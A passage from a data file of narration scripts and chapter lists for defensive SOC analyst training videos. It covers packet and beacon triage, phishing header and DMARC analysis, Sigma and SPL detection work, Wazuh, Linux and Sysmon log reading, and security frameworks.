      script: [["00:03", "A capture file is thousands of packets telling one story. The workflow is always the same: start with the summary, narrow to a host, narrow to a session, then read the content only of the session that matters."], ["00:22", "Ten filters cover almost every triage. Filters are cheap. And a display filter is not a capture filter: a capture filter decides what gets recorded, a display filter decides what you see. If the packet was never written to the file, no filter will find it."], ["00:43", "Two built-in summaries answer the first question in about ten seconds. The protocol hierarchy shows the mix, and mostly encrypted web traffic with a slice of file sharing is a normal workstation. Eighty percent file sharing on a workstation is not."], ["01:02", "The expert information panel lists what the tool thinks is wrong: retransmissions, zero windows, malformed packets, resets. Not all of it is malicious, but a sudden run of resets in one conversation is worth a look."], ["01:21", "Neither summary tells you what happened. They tell you where to look next, which is exactly what you need at the start."], ["01:31", "Malware that calls home usually calls home on a schedule. The schedule is the detection: the interval, the jitter, and the size. A browser refresh is irregular and large. A beacon is regular, small, and repeats."], ["01:50", "Jitter exists to defeat simple interval detection, so look at the distribution rather than one gap. If the mean is sixty seconds and the spread is two seconds, that is machine timing, not a human."], ["02:07", "DNS is the most reliable way out of a network, because almost every network allows it. Tunnelling hides data in the query: a long random label, a subdomain per chunk, and answers that carry data back."], ["02:26", "The answers matter as much as the questions. An unusually large text answer is how commands come back in. If you only log queries, you see half the conversation."], ["02:41", "Data leaving looks like data arriving, only the direction is wrong for that host. The signals are volume, timing, and destination. In a flow record you can state the volume and the destination; you cannot state what the data was, so say what the evidence supports."], ["03:02", "An intrusion detection rule is a header and options: action, protocol, addresses, ports, direction, then the detection content and the metadata. Three parts decide whether it is useful: the flow, the content that makes it specific, and the threshold on how often it may fire."], ["03:28", "Four captures to work through. For each one, find the infected host, the channel it calls home on, and what was taken. Then write one rule for the pattern you found, and prove it would have fired against the same capture."]] },
    { id: "v18", n: 18, title: "Phishing analysis", module: 10, min: 4, file: "soc-arena-m10.mp4",
      chapters: [["00:00", "Title"], ["00:03", "Received chain"], ["00:21", "A claim"], ["00:42", "Three headers"], ["01:01", "Classic pattern"], ["01:17", "SPF, DKIM, DMARC"], ["01:40", "SPF can pass"], ["02:01", "Link bounces"], ["02:21", "Follow, do not open"], ["02:40", "Attachments"], ["03:02", "Clone page"], ["03:30", "If they typed it"], ["03:44", "From the report button"]],
      note: "Headers bottom-up, alignment, the redirect chain, and what to write in the ticket.",
      script: [["00:03", "An email is a chain of handoffs. Every server that touches it adds a Received header at the top, so you read them from the bottom up. The bottom entry is the first server, and the top one is what delivered it to you."], ["00:21", "The bottom line is only a claim. A host calling itself mail.attacker.example at an address it chose handed this to your mail server. Everything above it is your own infrastructure being honest. So compare that address with the domain it claims to be."], ["00:42", "Three headers disagree with each other in almost every phish. From is what the user sees. Return-Path is where bounces go. Reply-To is where a reply actually goes. And Message-ID carries a domain of its own."], ["01:01", "The classic pattern: From is your bank, Return-Path is a compromised marketing domain, Reply-To is a free webmail address. The user sees the bank, and the reply goes to the attacker."], ["01:17", "Three controls sit over that, and the one that matters is alignment, not the pass. SPF says which addresses may send for a domain. DKIM signs the message so it cannot be altered. DMARC asks for both to line up with the From domain, and tells you what to do when they do not."], ["01:40", "Here is the part that catches people out. SPF can pass while the message is still a phish, because SPF checks the envelope sender, not the From header. The attacker sends from their own domain, with a valid record, and puts your bank in the From line."], ["02:01", "Phishing links rarely point at the payload directly. They bounce: a shortener, then a tracking domain, then a legitimate service abused as a redirector, then the harvest page. Each hop exists to defeat blocklists and to make the link look harmless."], ["02:21", "So submit the URL to a scanning service and follow the chain instead of opening it. The final landing page, the address it sits on, and the certificate are what you report. And check where a link really goes, not the words printed on it."], ["02:40", "The extension tells you less than the file's real type. A document with macros, a saved web page used as a local login form, a disk image that skips the usual warning, a shortcut that runs a command when double-clicked. Hash the attachment and check that hash before you open anything."], ["03:02", "The page that collects the password is the point of the campaign. It is usually a clone of a real login on a domain that looks close: a hyphen added, a different ending, a letter swapped for a lookalike. What you capture for the ticket is the final URL, the age of the domain, the certificate issuer, and whether the form posts anywhere else."], ["03:30", "If the user already typed their password, the response is a password reset plus revoking their sessions, not just a block. Say that in the ticket; it is the part people forget."], ["03:44", "And most real phish arrive through the report button, not a detection. Take the report, analyse it, classify it, then respond across the whole estate. Whoever reported it is rarely the only recipient."]] },
    { id: "v17", n: 17, title: "Detection engineering and Sigma", module: 9, min: 3, file: "soc-arena-m9.mp4",
      chapters: [["00:00", "Title"], ["00:03", "Five answers"], ["00:23", "Not a saved query"], ["00:30", "Three words"], ["00:50", "Different fixes"], ["01:09", "Tuning loop"], ["01:24", "Sigma"], ["01:39", "Boring fields"], ["01:54", "Conversion"], ["02:10", "Regex"], ["02:28", "Test it first"], ["02:43", "In a repository"], ["02:57", "Prove it fires"]],
      note: "Five answers before any query, then Sigma, conversion and the tuning loop.",
      script: [["00:03", "A detection is not a query. It is five answers written down before you write anything: what behaviour you are looking for, which data shows it, the logic that isolates it, the threshold that makes it mean something, and what you do when it fires."], ["00:23", "Write those five lines first. A rule without them is a query somebody saved."], ["00:30", "Three words that get mixed up. A false positive is an alert on activity that is not malicious. A false negative is malicious activity that never alerted. Benign is the awkward middle: the rule worked, the activity is real, and it is fine."], ["00:50", "The fixes are different. False positives mean the logic is too broad. False negatives mean you have a gap. Benign true positives mean the environment needs a documented exception, and the rule needs a comment saying why."], ["01:09", "Tuning is a loop, not a one-off. Run it, read every alert, classify each one, change one thing, run it again. Change three things at once and you learn nothing about which one mattered."], ["01:24", "Sigma is a way to write a detection once, in plain YAML, and convert it to whatever query language your SIEM speaks. You describe the logic, not the vendor."], ["01:39", "The boring fields are the ones that make a rule useful. False positives, level, and the ATT&CK tags. They are what the next analyst reads before deciding whether to trust it."], ["01:54", "Conversion is mechanical until it is not. Most of a rule translates cleanly. The parts that do not are exactly the parts worth knowing, because that is where the two systems think differently."], ["02:10", "You do not need to be a regex expert. You need six patterns that cover almost every triage question. Pull one value out of a line you cannot parse, or match a known shape, like an encoded PowerShell flag."], ["02:28", "Keep a regex tight, and test it before it goes near a rule. Ten lines that should match and ten that should not. A loose regex in a detection is a false positive generator."], ["02:43", "Rules kept in a wiki rot. Rules kept in a repository get reviewed, versioned and tested, and the commit history answers why a rule looks the way it does."], ["02:57", "And the rule you never saw fire is a rule you do not have. Write three, convert them, replay real events, and watch each one alert. Then tune one down and write down why."]] },
    { id: "v16", n: 16, title: "Frameworks, models and risk language", module: 8, min: 4, file: "soc-arena-m8.mp4",
      chapters: [["00:00", "Title"], ["00:03", "One language"], ["00:16", "Kill chain"], ["00:33", "The loop"], ["00:49", "Diamond"], ["01:10", "Pyramid"], ["01:32", "Tactic and technique"], ["01:54", "In a ticket"], ["02:04", "CVSS"], ["02:26", "Read the parts"], ["02:40", "Three words"], ["03:00", "Label and access"], ["03:21", "Pick one"]],
      note: "Five frameworks, each answering a different question, and the words that stop people mixing up risk.",
      script: [["00:03", "An alert is a fact. A framework is the language you use to explain that fact to somebody else. There are five worth knowing, and each one answers a different question."], ["00:16", "The Cyber Kill Chain cuts an intrusion into seven steps, from scouting the target to acting on it. It is a story with a beginning and an end, and its job is to tell you where in that story this alert sits."], ["00:33", "Real intrusions loop back and repeat steps, which the plain chain does not show. The Unified Kill Chain adds the second half, where the attacker is already inside and working toward the goal."], ["00:49", "The Diamond Model draws four corners: who is attacking, what tools they use, what infrastructure carries it, and who gets hurt. Every event sits in the middle. Once you know one corner you search the other three, and one alert becomes a scope."], ["01:10", "The Pyramid of Pain ranks the clues you can block by what each one costs the attacker. A file hash sits at the bottom: change one byte and it is worthless. An address is a little higher. A tool or a habit sits near the top, and that is expensive to replace."], ["01:32", "ATT&CK is a catalogue of what attackers actually do, and it has two layers. A tactic is the goal, like stealing credentials. A technique is how they get there, like pulling passwords out of memory. The same technique turns up under many tactics."], ["01:54", "In a ticket you name both. The technique tells the next analyst what to look for, and the tactic tells them why it matters."], ["02:04", "CVSS scores a vulnerability from zero to ten, and the number is built from parts. Can it be reached over the network, or does someone need to be at the keyboard? Does it need a password? Does it change anything, or only read? The score is only as good as those answers."], ["02:26", "A ten on a machine nobody can reach is not an emergency, and a five on your domain controller can be. Read the parts before you quote the number."], ["02:40", "Three words people mix up. A vulnerability is a weakness that exists. An exploit is the method that uses it. Risk is what happens to you if it is used: how likely, and how bad. You cannot patch risk, you can only reduce it."], ["03:00", "Two more words that settle most of your answers. Classification is the label on the data, public, internal or confidential. Access control is who is allowed to touch it. Once data is labelled, the question \"should this person see it\" answers itself."], ["03:21", "You do not need all five in one ticket. Pick the one that answers the question in front of you, name it, and move on. The vocabulary is there to make you understood, not to make you sound clever."]] },
    { id: "v15", n: 15, title: "Wazuh, the four parts", module: 7, min: 3, file: "soc-arena-m7.mp4",
      chapters: [["00:00", "Title"], ["00:03", "Four parts"], ["00:18", "Agent"], ["00:31", "Manager"], ["00:44", "Indexer"], ["01:00", "Dashboard"], ["01:22", "Decoder"], ["01:37", "Rule and level"], ["01:53", "When nothing fires"], ["02:16", "File integrity"], ["02:32", "Configuration score"], ["02:47", "Active response"], ["03:00", "Tuning"]],
      note: "Four parts, then the two words that decide whether an alert ever fires: decoder and rule.",
      script: [["00:03", "A SIEM is only useful if something is watching every machine. Wazuh is the free one you can run at home, and it has four parts. Learn which part does what and most of the confusion goes away."], ["00:18", "The agent is a small program on the machine you want to watch. It reads the logs there and sends them out. If the agent is down, that machine is invisible, and the dashboard will say so."], ["00:31", "The manager receives those logs. It decodes them and checks them against rules. It decides what is worth an alert, and how serious that alert is."], ["00:44", "The indexer stores the alerts so they can be searched fast. Think of a filing cabinet that answers questions. If the indexer is down, the alerts still exist but nothing can find them."], ["01:00", "The dashboard is only the window. It shows you what the indexer holds. If the dashboard breaks, your data is fine, you just cannot see it for a while."], ["01:22", "Now the two words that matter most. A decoder takes one raw line and pulls out fields. A field is a named piece of that line: the user, the address, the result."], ["01:37", "A rule looks at those fields and decides whether they mean something. It also sets a level, a number for how serious this is. The level decides whether you are told, or left alone."], ["01:53", "So when an alert never fires, ask two questions, in this order. Did the decoder produce the field? If not, the rule cannot see it. And is there a rule for this at all?"], ["02:16", "File integrity monitoring watches files that should never change, like system binaries. It records a fingerprint of each one and speaks up when that fingerprint changes. That is how you catch tampering."], ["02:32", "The security configuration assessment is a checklist run against the machine. It compares the host's settings to a known-good baseline and gives it a score. Use it to find the obvious holes first."], ["02:47", "Active response runs a command when a rule fires, such as blocking an address. It is powerful and easy to misuse. Turn it on for one narrow case, watch it for a week, then decide."], ["03:00", "And the habit that keeps a SIEM alive is tuning. When a rule is noisy, raise its level or add an exception for the case you know is fine. Never delete the rule, or you go blind to the real thing."]] },
    { id: "v14", n: 14, title: "Search and SPL craft", module: 6, min: 3, file: "soc-arena-m6.mp4",
      chapters: [["00:00", "Title"], ["00:03", "Read left to right"], ["00:17", "Time first"], ["00:30", "Start narrow"], ["00:42", "Fields"], ["01:00", "Two words"], ["01:13", "Stats"], ["01:27", "Two counts"], ["01:43", "Eval"], ["01:57", "Rex"], ["02:09", "Transaction"], ["02:22", "Eventstats"], ["02:34", "Tstats"]],
      note: "Read a search left to right: time first, then fields, stats, eval, rex, transaction, tstats.",
      script: [["00:03", "A search in SPL is a sentence you read left to right. The first part picks what data to look at. Every part after a pipe does one thing to the result before it."], ["00:17", "Time is the first thing you set, not the last. It is the cheapest filter you have, because it decides which data gets opened at all."], ["00:30", "So a good search starts narrow: one index, one sourcetype, one time window. Everything else comes after that."], ["00:42", "The next idea is a field. A field is a name the data already carries: the user, the source address, the result. Searching on a field is fast. Searching for words inside the raw text is slow."], ["01:00", "Two commands do the housekeeping. Table picks the columns you want to read. Fields keeps only what the next step needs, which is how you make a search faster."], ["01:13", "Then there is stats, the workhorse. Stats folds many rows into a few: how many events, grouped by something."], ["01:27", "Two counting words worth knowing. Distinct count tells you how many different ones there are. Values shows you which ones. One account or forty is a very different incident."], ["01:43", "Eval is how you make a field the log never gave you. An hour of the day, a ratio, a yes or no. If the data does not have it, you compute it."], ["01:57", "Rex pulls one value out of a raw line when no field exists for it. It is a last resort, and the tighter the pattern, the less it breaks."], ["02:09", "Transaction joins events that belong together. A login and the logout that follows it become one row. That is how separate lines turn into one story."], ["02:22", "Eventstats adds a summary back onto every row. So you can ask a better question: is this login normal for this user, or is it the odd one out?"], ["02:34", "And when you need speed, tstats reads the index's own summary instead of the raw events. It is fast because it never reads the text. The trade is that it only sees fields that were indexed."]] },
    { id: "v13", n: 13, title: "Six steps to your SIEM", module: 5, min: 3, file: "soc-arena-m5.mp4",
      chapters: [["00:00", "Title"], ["00:03", "The pipeline"], ["00:16", "Collect"], ["00:29", "Parse"], ["00:46", "Normalise"], ["01:01", "Index"], ["01:16", "Correlate"], ["01:30", "Alert"], ["01:43", "Three words"], ["01:57", "Start narrow"], ["02:15", "What breaks"], ["02:31", "Quiet alert"], ["02:43", "Ask the question"]],
      note: "Collect, parse, normalise, index, correlate, alert - and which stage broke.",
      script: [["00:03", "A log does not appear in your SIEM by magic. It travels through six steps. If a search looks wrong, one of those six is where it broke."], ["00:16", "Step one is collect. Something has to pick the event up off the machine and carry it. If this step fails, nothing downstream exists at all."], ["00:29", "Step two is parse. The machine turns a line of text into pieces with names: this is the user, this is the address, this is the result. Without that you can still read the line, but you cannot filter on it."], ["00:46", "Step three is normalise. Every vendor uses a different word for the same thing. Normalising picks one word for everyone, so user always means user."], ["01:01", "Step four is index. That is the cupboard the data is stored in, arranged so questions get answered quickly. Searching the wrong cupboard is why some searches take ten minutes."], ["01:16", "Step five is correlate. One event is rarely a story. Correlation puts events from different machines side by side, so you can see the order things happened in."], ["01:30", "Step six is alert, and keep. A rule decides when to interrupt a person. Retention decides how long the evidence stays afterwards."], ["01:43", "Three words explain why a search is fast or slow. Index is the cupboard. Sourcetype is the format. Field is a name you can filter on."], ["01:57", "So start narrow: one index, one sourcetype, one time window, then filter on a field. A search that starts with a wildcard and no time range reads everything, and teaches you nothing."], ["02:15", "Parsing breaks quietly. A vendor changes a log format, the fields come out empty, and every alert built on them stops firing. Nothing looks wrong. The dashboard just shows zero."], ["02:31", "That is why a quiet alert deserves a question. Before you believe no failed logins today, check that the data is still arriving."], ["02:43", "So when a SIEM misbehaves, ask which of the six steps is failing. Collect, parse, normalise, index, correlate, alert. The answer is almost always in the first three."]] },
    { id: "v12", n: 12, title: "Where Linux writes it down", module: 3, min: 3, file: "soc-arena-m3.mp4",
      chapters: [["00:00", "Title"], ["00:03", "Three notebooks"], ["00:17", "auth.log"], ["00:31", "journald"], ["00:46", "auditd"], ["01:02", "The sudo line"], ["01:25", "The common alert"], ["01:41", "Same source"], ["01:56", "Hiding places"], ["02:18", "Cron"], ["02:34", "Keys"], ["02:49", "History"], ["03:06", "Close"]],
      note: "Three notebooks: auth.log, journald, auditd - and which one holds the answer.",
      script: [["00:03", "A Linux machine writes down almost everything it does. It keeps that record in three different notebooks, and knowing which notebook holds the answer is most of the job."], ["00:17", "The first notebook is auth.log. This is the sign-in sheet: who logged in, who failed, and who used sudo. If your question starts with who, start here."], ["00:31", "The second notebook is journald. It records the same events, but it also knows which service wrote them. So journald answers a different question: what was running when this happened."], ["00:46", "The third notebook is auditd, and it is the deepest one. auth.log says someone became root. auditd says exactly what they did next: which files they opened, and which programs they ran."], ["01:02", "Here is the line that solves most Linux alerts. It says a user ran sudo, then it names the command. If the command is a shell, a human just got a root terminal. If it is a package manager, something was installed. Same word, sudo, two very different stories."], ["01:25", "Now the most common Linux alert you will ever see. A handful of failed passwords, then a success, then a sudo. Read those three lines as one story, not three separate events."], ["01:41", "The question that decides it is the address. Did the failures and the success come from the same place? If they did, that is not noise. That is someone who got in."], ["01:56", "Once an attacker is inside, they try to stay inside. On Linux there are four usual hiding places: a scheduled job, a service that starts at boot, an extra SSH key, and a line added to a shell profile. Each one leaves a different fingerprint."], ["02:18", "A scheduled job is called cron. A normal job runs a backup at two in the morning. A planted one often runs every minute, and it pipes something from the internet straight into a shell."], ["02:34", "The quietest way back in is a key. A new public key in the .ssh folder lets someone return without a password, even after you change one. That is why you look for new keys first."], ["02:49", "One warning before you trust a shell history file. It is written when the shell closes, and the user can edit it. A missing command proves nothing. A gap where a shell was definitely open proves a lot."], ["03:06", "So: auth.log tells you who got in. journald tells you what was running at the time. auditd tells you what they actually did. Read the sign-in sheet, then follow the action."]] },
    { id: "v11", n: 11, title: "What a SOC actually does", module: 1, min: 3, file: "soc-arena-m1bb.mp4",
      chapters: [["00:00", "A building at night"], ["00:22", "One small room"], ["00:39", "What an alert is"], ["01:03", "The queue goes up"], ["01:40", "Not an attack"], ["01:55", "How long it sat"], ["02:05", "The job"], ["02:15", "Close"]],
      note: "A room full of people whose job is to notice.",
      script: [
        ["00:00", "Imagine a big building at night, full of smoke alarms, and one small room where a couple of people sit watching a board."],
        ["00:11", "When an alarm lights up, their job is not to run at it. Their job is to decide: is there really a fire, and who do we call?"],
        ["00:23", "A SOC is that room, for a company's computers."],
        ["00:27", "SOC stands for security operations centre. It is a team, on a shift, watching the alarms a company's systems raise."],
        ["00:40", "The alarms are called alerts. An alert is a message a machine writes when it sees something it was told to watch for."],
        ["00:49", "The alert is only a message. It does not know whether the thing is bad."],
        ["00:56", "That is why the room exists. A person reads the alert and decides."],
        ["01:03", "The people work in levels. The first level, L1, takes the queue of alerts as they arrive."],
        ["01:12", "For each alert, L1 answers three questions: what happened, is it real, and what do I do about it."],
        ["01:21", "Then it either closes the alert with a note, or passes it up to L2, the level that digs deeper."],
        ["01:31", "Above that sits L3, the people who write the alarms in the first place, so the room gets fewer useless ones."],
        ["01:40", "Most of what L1 sees is not an attack. A scanner, a wrong password, a laptop updating itself. Closing those properly is the job, not a waste of time."],
        ["01:55", "The number that matters most is how long an alert sits before a person looks at it. Hours make it worthless."],
        ["02:05", "So the job is not catching hackers all day. It is reading fast, deciding honestly, and writing down why."],
        ["02:16", "That is the room. The rest of this module gives you the queue, the lab, and your first search."],
      ] },
    { id: "v1", n: 1, title: "The TCP handshake in logs", module: 4, min: 3, file: "soc-arena-v1f.mp4",
      chapters: [["00:00", "The call"], ["00:24", "Client and server"], ["00:42", "SYN, SYN-ACK, ACK"], ["01:14", "Packets, addresses, ports"], ["01:46", "The log"], ["01:55", "When it goes wrong"], ["02:42", "Beacon"], ["02:59", "How to read it"]],
      note: "What the three packets look like once a sensor has written them down.",
      script: [
        ["00:00", "Imagine you call a friend, and before either of you says anything real, you check the line is actually working."],
        ["00:09", "You say, can you hear me? They say, yes, I hear you. You say, good, so do I."],
        ["00:19", "Only then do you start the actual conversation."],
        ["00:24", "Computers do exactly the same thing before they talk. It has a name: the handshake."],
        ["00:32", "One of them asks, the other answers. The one asking is called the client, the one answering is the server."],
        ["00:42", "They swap three short messages, and each one has a name."],
        ["00:48", "The first is SYN, short for synchronise. Think of it as: can you hear me?"],
        ["00:55", "The second is SYN-ACK. It means: yes, I hear you, and can you hear me?"],
        ["01:04", "The third is ACK, short for acknowledge. It means: yes, I hear you too. Now we can talk."],
        ["01:15", "Each of those messages is called a packet. A packet is just a small piece of data with an address on it."],
        ["01:24", "The address has two halves. The IP address says which computer. The port says which door on that computer."],
        ["01:35", "So a port is a door. The website sits behind door four four three, and your computer opens a random door of its own to hear the reply."],
        ["01:47", "Every one of these messages gets written down by the firewall. Three messages, three lines."],
        ["01:55", "Now the useful part. Those lines tell you when something is wrong."],
        ["02:01", "If you only ever see the first message, the one asking to talk, and nothing ever comes back, nobody was home. A machine doing that to many doors in a row is looking for a way in. We call that a port scan."],
        ["02:19", "If you see the first two and never the third, the conversation started and never finished. Usually the client gave up, or the reply got lost."],
        ["02:31", "And if you see all three, all that proves is that two computers managed to say hello. It does not prove the traffic was allowed, or safe."],
        ["02:42", "Last one. If the same two computers say hello at exactly the same interval, again and again, that is not a person browsing. That is a machine checking in. We call that a beacon."],
        ["02:59", "So when a network alert lands on your desk: look at the flags first, which is simply which of the three messages you have. Then count them. Then, and only then, look at what was carried."],
        ["03:15", "Next, read the networking lesson, then run the firewall log exercise."]
      ] },
    { id: "v2", n: 2, title: "Sysmon process trees", module: 2, min: 2, file: "soc-arena-v2b.mp4",
      chapters: [["00:00", "Parent and child"], ["00:10", "One event, three facts"], ["00:27", "A normal morning"], ["00:39", "The alert"], ["00:52", "Read the command line"], ["01:07", "Walk up"], ["01:15", "Walk down"], ["01:24", "The question at L1"], ["01:42", "Read the tree"]],
      note: "Why winword.exe spawning PowerShell is the whole alert.",
      script: [
        ["00:00", "Module 2. Sysmon process trees. If you only learn one thing about Windows triage, make it this."],
        ["00:10", "Sysmon event one records every process that starts on the machine, and who started it."],
        ["00:18", "So a log line is never just a program. It is a parent, a child, and a command line."],
        ["00:28", "Here is a normal morning."],
        ["00:31", "Explorer starts Chrome. Chrome starts its own children. Everything belongs to something."],
        ["00:39", "Now here is the alert."],
        ["00:42", "Word just started PowerShell."],
        ["00:45", "That pair should never happen. Word has no business launching a shell."],
        ["00:52", "Then read the command line: encoded, hidden, and pulling something down."],
        ["00:59", "That pair, on that line, is the whole alert. You do not need to know the malware yet."],
        ["01:07", "Now walk up. Who started Word? An email attachment, opened by the user."],
        ["01:16", "And walk down. What did PowerShell start? A connection out, and a file on disk."],
        ["01:24", "Parent to child, one direction, and that is how you rebuild what happened."],
        ["01:31", "So the question at L1 is never whether the file is bad. It is whether this parent had any business starting this child."],
        ["01:42", "Read the Sysmon lesson next, then run the process tree exercise."]
      ] },
    { id: "v3", n: 3, title: "Why DMARC alignment fails", module: 10, min: 9, chapters: [["00:00", "SPF passes"], ["02:20", "DKIM passes"], ["05:10", "Alignment, on a real header"]], note: "SPF passes, DKIM passes, and the mail is still a phish." },
    { id: "v4", n: 4, title: "Stats vs eval in SPL", module: 6, min: 8, chapters: [["00:00", "Rows in, rows out"], ["02:40", "Where each command sits"], ["05:50", "The mental model"]], note: "The model that makes SPL click." },
    { id: "v5", n: 5, title: "Tactics vs techniques", module: 8, min: 6, chapters: [["00:00", "The why"], ["01:30", "The how"], ["03:40", "Reading a technique page"]], note: "ATT&CK without the confusion." },
    { id: "v6", n: 6, title: "Sigma to SPL", module: 9, min: 9, chapters: [["00:00", "One rule"], ["03:00", "Converted live"], ["06:10", "What does not survive"]], note: "One rule, converted live, including the parts that do not survive translation." },
    { id: "v7", n: 7, title: "Building a timeline by hand", module: 13, min: 10, chapters: [["00:00", "Eight scattered lines"], ["03:20", "Ordering"], ["07:00", "Defending the sequence"]], note: "From eight scattered log lines to a sequence you can defend in a report." },
    { id: "v8", n: 8, title: "Beacon maths", module: 11, min: 8, chapters: [["00:00", "Interval"], ["02:10", "Jitter"], ["05:00", "Size"]], note: "How to tell a scheduled check-in from a browser refresh." },
    { id: "v9", n: 9, title: "Reading a sandbox report", module: 15, min: 7, chapters: [["00:00", "The five parts"], ["02:30", "Process tree"], ["04:50", "What is noise"]], note: "Which five parts of the report matter to an L1." },
    { id: "v10", n: 10, title: "The 5-tuple triage method", module: 4, min: 6, chapters: [["00:00", "The first thing"], ["02:00", "One real alert"], ["04:30", "Writing it down"]], note: "The first thing to do with any network alert, worked on one real alert." }
  ]
};
